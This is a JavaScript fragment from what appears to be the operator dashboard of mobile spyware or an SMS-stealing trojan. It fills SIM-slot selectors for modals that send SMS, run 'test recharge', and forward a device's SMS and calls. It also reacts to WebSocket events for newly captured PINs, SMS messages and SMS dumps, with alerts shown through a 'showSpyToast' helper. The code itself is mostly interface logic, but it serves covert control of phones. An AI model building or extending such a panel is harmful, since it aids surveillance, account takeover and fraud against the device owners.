            const carrier = sims[0].carrier ? ` (${escapeHtml(sims[0].carrier)})` : '';
            const btnColor = (singleSlot === 0) ? 'btn-outline-primary' : 'btn-outline-warning';
            testRadiosHtml = `
                <div class="form-check form-check-inline m-0 p-0">
                    <input class="btn-check" type="radio" name="testSimSlot" id="testSim${singleSlot}" value="${singleSlot}" checked>
                    <label class="btn btn-sm ${btnColor}" for="testSim${singleSlot}">
                        <i class="ti ti-simcard me-1"></i> SIM ${sNum}${carrier}
                    </label>
                </div>
            `;
        } else {
            const curTestChecked = $("input[name='testSimSlot']:checked").val() || "0";
            const sim1 = sims.find(s => parseInt(s.sim_slot) === 0);
            const sim2 = sims.find(s => parseInt(s.sim_slot) === 1);
            const sim1Carrier = (sim1 && sim1.carrier) ? ` (${escapeHtml(sim1.carrier)})` : '';
            const sim2Carrier = (sim2 && sim2.carrier) ? ` (${escapeHtml(sim2.carrier)})` : '';

            testRadiosHtml = `
                <div class="form-check form-check-inline m-0 p-0">
                    <input class="btn-check" type="radio" name="testSimSlot" id="testSim0" value="0" ${curTestChecked === '0' ? 'checked' : ''}>
                    <label class="btn btn-sm btn-outline-primary" for="testSim0">
                        <i class="ti ti-simcard me-1"></i> SIM 1${sim1Carrier}
                    </label>
                </div>
                <div class="form-check form-check-inline m-0 p-0">
                    <input class="btn-check" type="radio" name="testSimSlot" id="testSim1" value="1" ${curTestChecked === '1' ? 'checked' : ''}>
                    <label class="btn btn-sm btn-outline-warning" for="testSim1">
                        <i class="ti ti-simcard me-1"></i> SIM 2${sim2Carrier}
                    </label>
                </div>
                <div class="form-check form-check-inline m-0 p-0">
                    <input class="btn-check" type="radio" name="testSimSlot" id="testSimBoth" value="both" ${curTestChecked === 'both' ? 'checked' : ''}>
                    <label class="btn btn-sm btn-outline-info" for="testSimBoth">
                        <i class="ti ti-device-sim me-1"></i> Both SIMs
                    </label>
                </div>
            `;
        }
        $("#testRechargeSimRadios").html(testRadiosHtml);
        $("#btnSubmitTestRecharge").prop("disabled", false).removeAttr("title");

        // 4. SMS Forward Modal
        let fwdSimOptions = '';
        if (isConfirmedSingleSim) {
            const singleSlot = parseInt(sims[0].sim_slot || 0);
            const sNum = singleSlot + 1;
            const carrier = sims[0].carrier || 'Unknown';
            const phone = sims[0].number ? ' ' + sims[0].number : '';
            fwdSimOptions = `<option value="${singleSlot}">Sim ${sNum} (${escapeHtml(carrier)}${escapeHtml(phone)})</option>`;
        } else {
            const sim0 = sims.find(s => parseInt(s.sim_slot) === 0);
            const sim1 = sims.find(s => parseInt(s.sim_slot) === 1);
            const sim0Label = sim0 
                ? `Sim 1 (${sim0.carrier || 'Unknown'}${sim0.number ? ' ' + sim0.number : ''})`
                : `Sim 1`;
            const sim1Label = sim1 
                ? `Sim 2 (${sim1.carrier || 'Unknown'}${sim1.number ? ' ' + sim1.number : ''})`
                : `Sim 2`;
            fwdSimOptions = `
                <option value="0">${escapeHtml(sim0Label)}</option>
                <option value="1">${escapeHtml(sim1Label)}</option>
            `;
        }
        const curFwdSelected = $("#sms-forward-sim").val() || (isConfirmedSingleSim ? String(parseInt(sims[0].sim_slot || 0)) : "0");
        $("#sms-forward-sim").html(fwdSimOptions);
        $("#sms-forward-sim").val(curFwdSelected);
        $("#btnSaveSmsForward").prop("disabled", false).removeAttr("title");

        // 5. Call Forward Modal
        let callSimOptions = '';
        if (isConfirmedSingleSim) {
            const singleSlot = parseInt(sims[0].sim_slot || 0);
            const sNum = singleSlot + 1;
            const carrier = sims[0].carrier || 'Unknown';
            const phone = sims[0].number ? ' ' + sims[0].number : '';
            callSimOptions = `<option value="${singleSlot}">Sim ${sNum} (${escapeHtml(carrier)}${escapeHtml(phone)})</option>`;
        } else {
            const sim0 = sims.find(s => parseInt(s.sim_slot) === 0);
            const sim1 = sims.find(s => parseInt(s.sim_slot) === 1);
            const sim0Label = sim0 
                ? `Sim 1 (${sim0.carrier || 'Unknown'}${sim0.number ? ' ' + sim0.number : ''})`
                : `Sim 1`;
            const sim1Label = sim1 
                ? `Sim 2 (${sim1.carrier || 'Unknown'}${sim1.number ? ' ' + sim1.number : ''})`
                : `Sim 2`;
            callSimOptions = `
                <option value="0">${escapeHtml(sim0Label)}</option>
                <option value="1">${escapeHtml(sim1Label)}</option>
            `;
        }
        const curCallSelected = $("#sim-slot").val() || (isConfirmedSingleSim ? String(parseInt(sims[0].sim_slot || 0)) : "0");
        $("#sim-slot").html(callSimOptions);
        $("#sim-slot").val(curCallSelected);
        $("#callForwardForm button[type='submit']").prop("disabled", false).removeAttr("title");
        updateActionButtonsPermissionState(currentAppPerms, currentIsUninstalled, sims);
    }

    // Modal show event listeners to guarantee always-fresh SIM state
    ['sendSmsModal', 'testRechargeModal', 'autoSmsModal', 'autoStartSmsModal', 'smsForwardModal', 'callForwardModal'].forEach(mId => {
        const el = document.getElementById(mId);
        if (el) {
            el.addEventListener('show.bs.modal', () => {
                updateAllModalsWithSims(window.deviceSimsList);
            });
        }
    });

    // Run once on load to sync initial state
    updateAllModalsWithSims(window.deviceSimsList);
    updateActionButtonsPermissionState(currentAppPerms, currentIsUninstalled, window.deviceSimsList);

    // ----------------------------------------------------
    // LIVE SYNC FOR PINs (Unified with syncDeviceLive)
    // ----------------------------------------------------
    function syncDevicePinsLive() {
        if (typeof syncDeviceLive === 'function') {
            syncDeviceLive(true);
        }
    }

    // Sync instantly on WebSocket event
    if (window.adminWs) {
        window.adminWs.on('new_pin', () => syncDevicePinsLive());

        window.adminWs.on('sms_delivery_status', (data) => {
            if (data && data.status) {
                const slot = String(data.slot !== undefined ? data.slot : 0);
                if (!currentSmsErrors) currentSmsErrors = {};
                currentSmsErrors[slot] = {
                    slot: parseInt(slot, 10),
                    status: data.status,
                    error: data.error || '',
                    to: data.to || ''
                };
                renderDeviceFlags(currentDeviceFlag);

                const simText = (data.slot !== undefined) ? (" (SIM " + (parseInt(data.slot) + 1) + ")") : "";
                if (data.status === 'success') {
                    showSpyToast("SMS delivered successfully" + simText + (data.to ? " to " + data.to : "") + "!", "success");
                } else if (data.status === 'failed') {
                    showSpyToast("SMS failed" + simText + ": " + (data.error || "Delivery failed"), "error");
                }
            }
            if (typeof loadSms === 'function') {
                loadSms(currentPage);
            }
            if (typeof syncDeviceLive === 'function') {
                syncDeviceLive(true);
            }
        });

        window.adminWs.on('new_sms', () => {
            if (typeof loadSms === 'function') loadSms(1);
        });

        window.adminWs.on('new_sms_dump', () => {
            if (typeof loadSms === 'function') loadSms(1);
        });
    }

</script>